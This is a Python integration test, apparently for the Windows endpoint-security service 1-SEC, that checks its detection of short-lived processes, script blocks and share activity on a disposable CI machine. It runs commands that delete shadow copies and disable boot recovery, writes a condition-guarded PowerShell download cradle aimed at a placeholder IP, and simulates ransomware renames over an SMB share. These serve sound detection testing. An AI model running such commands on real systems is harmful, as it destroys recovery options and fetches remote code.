"""What 1-SEC sees on Windows: short programs, recovery switched off, scripts, shares.

Usage (as administrator, on a CI runner): windows_host.py short | logs
It switches auditing, deletes shadow copies and makes a share, so it runs only
on a throwaway GitHub machine. ONESEC_BIN names the built program.
"""
import json
import os
import re
import secrets
import socket
import subprocess
import sys
import tempfile
import time
import uuid
import winreg
from pathlib import Path

from lib import BIN, Engine, check, run_row, sh, wait

HOME = Path(os.environ["ProgramData"]) / "1-SEC"
SYSTEM32 = Path(os.environ["SystemRoot"]) / "System32"
STARTS, SHARES = (f"/subcategory:{{{n}-69AE-11D9-BED3-505054503030}}" for n in ("0CCE922B", "0CCE9244"))
LINES = (r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit", "ProcessCreationIncludeCmdLine_Enabled")
RUNS = 300


def powershell(text, **kw):
    return sh("powershell", "-NoProfile", "-Command", text, **kw)


def registry(key, name):
    try:
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key) as k:
            return winreg.QueryValueEx(k, name)[0]
    except OSError:
        return None


def recorded():
    """What Windows itself says it writes about program starts."""
    line = [r for r in sh("auditpol", "/get", STARTS, "/r").stdout.splitlines() if "0CCE922B" in r.upper()][0]
    return line.split(",")[4], registry(*LINES)


class Service(Engine):
    """The installed service, read with the key for administrators."""

    def __init__(self):
        self.tls, self.host, self.port = None, "127.0.0.1", 1780

    @property
    def key(self):
        return (HOME / "administrator-key").read_text()

    def cli(self, *args):
        env = {k: v for k, v in os.environ.items() if not k.startswith("ONESEC_")} | {"NO_COLOR": "1"}
        return sh(BIN, *args, check_exit=False, env=env, timeout=240)

    def install(self, *args):
        done = self.cli("service", "install", "--yes", *args)
        if done.returncode:
            raise RuntimeError(f"install {args}: {done.stdout[-1500:]}{done.stderr[-1500:]}")
        return done.stdout


def burst(mark):
    """Programs that end at once. Windows counts them, not 1-SEC."""
    began = time.monotonic()
    for n in range(RUNS):
        subprocess.run([str(SYSTEM32 / "whoami.exe"), "/user", "/fo", mark], capture_output=True)
    return time.monotonic() - began


def matches(engine):
    return engine.get("/api/v1/status")["custom_rules"]["matches"]


def short():
    sh("auditpol", "/set", STARTS, "/success:disable")
    before = recorded()
    service = Service()
    mark = "ONESEC-" + secrets.token_hex(6)
    try:
        check("the normal service changes no auditing", "Windows record" not in service.install("--no-start") and recorded() == before, recorded())
        rules = Path(tempfile.mkdtemp(prefix="rules-", dir=HOME))
        (rules / "own.yml").write_text(json.dumps({
            "title": "Own rule: a short program", "id": str(uuid.uuid4()), "level": "low", "logsource": {"category": "process_creation", "product": "windows"},
            "detection": {"sel": {"Image|endswith": "\\whoami.exe", "CommandLine|contains": mark}, "condition": "sel"}}))
        settings = (HOME / "config.yaml").read_text("utf-8")
        # The same records are also asked for as a log source, which must not count them twice.
        settings = re.sub(r"(?m)^    - type: windows_signins\n      tag: .*$", "    - type: windows_events\n      groups: [signins, processes]", settings)
        settings += f"\nrules:\n  paths: ['{rules}']\n"
        (HOME / "config.yaml").write_text(settings, "utf-8")
        print(settings, flush=True)

        sh("sc.exe", "start", "1sec")
        wait(lambda: service.cli("service", "status").returncode == 0, 90, 2)
        monitor = wait(lambda: (lambda m: m if m["kernel_events"]["state"] != "starting" else None)(service.evidence("runtime_watcher")["process_monitor"]), 30)
        check("without records it says so", monitor["short_programs"] is False and monitor["kernel_events"]["reason"] == "auditing_off", monitor)
        seconds = burst(mark)
        time.sleep(5)
        few = matches(service)
        check("without records most short programs are missed", few < RUNS / 2, f"{few} of {RUNS} seen, {seconds:.0f} s")

        said = service.install("--full")
        print(said, flush=True)
        check("--full asks Windows for records", "auditpol.exe" in said and "some programs are given a password" in said and recorded() != before and recorded()[1] == 1, recorded())
        state = json.loads(service.cli("service", "status", "--json").stdout)
        check("the status says it", "every program start" in state["sees"], state["sees"])
        monitor = wait(lambda: (lambda m: m if m["short_programs"] else None)(service.evidence("runtime_watcher")["process_monitor"]), 60)
        check("the service reads the records", monitor and monitor["state"] == "observed" and monitor["kernel_events"]["state"] == "observed", monitor)
        start = time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime())
        seconds = burst(mark)
        wait(lambda: matches(service) >= RUNS, 60, 1)
        time.sleep(8)
        query = f"*[System[(EventID=4688) and TimeCreated[@SystemTime>='{start}']]]"
        truth = sh("wevtutil", "qe", "Security", "/f:xml", "/q:" + query).stdout.count(mark)
        seen = matches(service)
        check("every short program is seen once", truth == RUNS and seen == RUNS, f"{seen} seen of {RUNS} started in {seconds:.0f} s; Windows recorded {truth}")

        # Programs that run on are found by the poll and by the record.
        long = [subprocess.Popen([str(SYSTEM32 / "PING.EXE"), "-n", "20", "127.0.0.1"], stdout=subprocess.DEVNULL) for _ in range(5)]
        observed = service.evidence("runtime_watcher")["process_monitor"]["observed_starts"]
        for p in long:
            p.wait(60)
        print(f"observed starts {observed}", flush=True)
        recovery(service)

        service.install("--full=false")
        check("the old auditing is back", recorded() == before, f"{recorded()}, before {before}")
        service.install("--full")
        done = service.cli("service", "uninstall", "--purge", "--yes")
        check("also after uninstall", done.returncode == 0 and recorded() == before and not HOME.exists(), f"{recorded()}, before {before}; {done.stderr[-500:]}")
    except Exception:
        log = HOME / "1sec.log"
        print(log.read_text("utf-8", "replace")[-4000:] if log.exists() else "no log", flush=True)
        raise
    finally:
        service.cli("service", "uninstall", "--purge", "--yes")
        sh("auditpol", "/set", STARTS, "/success:disable", check_exit=False)


def recovery(engine):
    """Real commands that take away the ways back. This computer is thrown away."""
    made = powershell("(Invoke-CimMethod -ClassName Win32_ShadowCopy -MethodName Create -Arguments @{Volume='C:\\'}).ReturnValue", check_exit=False)
    print(f"shadow copy made: {made.stdout.strip()} {made.stderr.strip()[-300:]}", flush=True)
    for row, command, words in (("shadow copies deleted", ["vssadmin", "delete", "shadows", "/all", "/quiet"], "shadow"),
                                ("recovery switched off", ["bcdedit", "/set", "{default}", "recoveryenabled", "no"], "recovery")):
        known = {a["id"] for a in engine.alerts()}
        done = sh(*command, check_exit=False)
        print(f"{' '.join(command)}: exit {done.returncode} {(done.stdout + done.stderr).strip()[-300:]}", flush=True)

        def new():
            return [a for a in engine.alerts() if a["id"] not in known and a["severity"] in ("HIGH", "CRITICAL", "MEDIUM")]
        wait(new, 20)
        time.sleep(8)
        found = new()
        check(f"{row}: one alert", len(found) == 1 and words in json.dumps(found[0]).lower(), [(a["module"], a["type"], a["severity"], a["title"], a["description"][:200]) for a in found])
    sh("bcdedit", "/set", "{default}", "recoveryenabled", "yes", check_exit=False)


def logs():
    key = r"SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
    with winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, key) as k:
        winreg.SetValueEx(k, "EnableScriptBlockLogging", 0, winreg.REG_DWORD, 1)
    sh("auditpol", "/set", SHARES, "/success:enable")
    extra = {"collectors": {"enabled": True, "sources": [{"type": "windows_events", "groups": ["powershell", "shares"]}]}}
    with Engine({"runtime_watcher": {"process_monitor": True}, "ransomware": {}}, extra=extra) as engine:
        time.sleep(4)
        script(engine)
        share(engine)
    sh("auditpol", "/set", SHARES, "/success:disable")
    winreg.DeleteKey(winreg.HKEY_LOCAL_MACHINE, key)


def script(engine):
    """The words are there, but the condition is false, so nothing is downloaded."""
    folder = tempfile.mkdtemp(prefix="script-")
    quiet, loud = os.path.join(folder, "report.ps1"), os.path.join(folder, "update.ps1")
    with open(quiet, "w") as f:
        f.write("Get-ChildItem $env:TEMP | Sort-Object Length | Select-Object -First 3 | Out-Null\nWrite-Output 'done'\n")
    with open(loud, "w") as f:
        f.write("if ($args[0] -eq 'never') {\n  " + "I" + "EX (New-Object Net.WebClient)." + "Download" + "String('http://192.0.2.1/a.ps1')\n}\nWrite-Output 'done'\n")
    run = ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File"]
    check("the ordinary script ran", "done" in sh(*run, quiet).stdout, "done")
    time.sleep(8)
    check("an ordinary script stays quiet", not engine.alerts("runtime_watcher"), [(a["type"], a["title"]) for a in engine.alerts("runtime_watcher")])
    done = sh(*run, loud, check_exit=False)
    print(f"script: exit {done.returncode} {(done.stdout + done.stderr)[-400:]}", flush=True)
    wait(lambda: engine.alerts("runtime_watcher"), 20)
    time.sleep(6)
    found = engine.alerts("runtime_watcher")
    check("the text of a script gives one alert that names record 4104", len(found) == 1 and found[0]["type"] == "download_cradle" and "4104" in json.dumps(found[0]),
          [(a["type"], a["severity"], a["title"], a["description"][:300], a.get("metadata")) for a in found])


def share(engine):
    folder = tempfile.mkdtemp(prefix="share-")
    name = "onesec" + secrets.token_hex(3)
    powershell(f"New-SmbShare -Name {name} -Path '{folder}' -FullAccess Everyone | Out-Null")
    # 1-SEC leaves out what comes from 127.0.0.1, so the share is used by the other address of this computer.
    there = rf"\\{socket.gethostbyname(socket.gethostname())}\{name}"
    try:
        for n in range(20):
            with open(os.path.join(there, f"{n}.docx"), "wb") as f:
                f.write(os.urandom(5000))
        time.sleep(8)
        print(f"shares: {engine.evidence('ransomware').get('shares')}", flush=True)
        check("files copied to a share stay quiet", not engine.alerts("ransomware"), [a["description"] for a in engine.alerts("ransomware")])
        for n in range(10):
            os.rename(os.path.join(there, f"{n}.docx"), os.path.join(there, f"{n}.docx.k7x2q"))
        wait(lambda: engine.alerts("ransomware"), 30)
        time.sleep(5)
        found = engine.alerts("ransomware")
        records = sh("wevtutil", "qe", "Security", "/c:12", "/rd:true", "/f:text", "/q:*[System[(EventID=5145)]]").stdout
        check("ten files renamed over a share give one alert with address and user", len(found) == 1 and os.environ["USERNAME"].lower() in found[0]["description"].lower(),
              [a["description"] for a in found] or f"{engine.evidence('ransomware').get('shares')}\n{records[-6000:]}")
    finally:
        powershell(f"Remove-SmbShare -Name {name} -Force", check_exit=False)


if __name__ == "__main__":
    if os.environ.get("GITHUB_ACTIONS") != "true":
        sys.exit("This test changes the settings of Windows. It runs only on a throwaway GitHub machine.")
    run_row("windows-" + sys.argv[1], {"short": short, "logs": logs}[sys.argv[1]])
